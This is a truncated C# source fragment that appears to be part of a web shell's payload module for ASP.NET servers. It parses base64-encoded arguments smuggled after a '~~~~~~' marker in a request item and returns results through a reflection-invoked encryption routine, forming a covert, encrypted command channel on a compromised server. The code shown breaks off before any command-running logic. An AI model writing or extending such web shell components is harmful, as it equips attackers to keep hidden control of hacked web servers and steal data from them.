using System;
using System.Web;
using System.Reflection;
using System.Text;
using System.Collections.Generic;
using System.IO;
using System.Diagnostics;
using System.Collections;
public class U
{
    static HttpContext C;
    static object T;
    static string B(string s) { return Convert.ToBase64String(Encoding.UTF8.GetBytes(s)); }
    static Dictionary<string, string> P()
    {
        Dictionary<string, string> d = new Dictionary<string, string>();
        byte[] pl = (byte[])C.Items["k1"];
        string s = Encoding.UTF8.GetString(pl);
        int i = s.LastIndexOf("~~~~~~");
        if (i < 0) { return d; }
        foreach (string kv in s.Substring(i + 6).Split(','))
        {
            int c = kv.IndexOf(':');
            if (c > 0)
            {
                string k = kv.Substring(0, c);
                string v = Encoding.UTF8.GetString(Convert.FromBase64String(kv.Substring(c + 1)));
                d[k] = v;
            }
        }
        return d;
    }
    static void Out(string json)
    {
        MethodInfo enc = T.GetType().GetMethod("Encrypt", BindingFlags.Instance | BindingFlags.NonPublic | BindingFlags.Public);
        byte[] r = (byte[])enc.Invoke(T, new object[] { Encoding.UTF8.GetBytes(json) });
        C.Response.OutputStream.Write(r, 0, r.Length);
        C.Response.OutputStream.Flush();
    }
    static string Q(string s) { return "\"" + B(s) + "\""; }
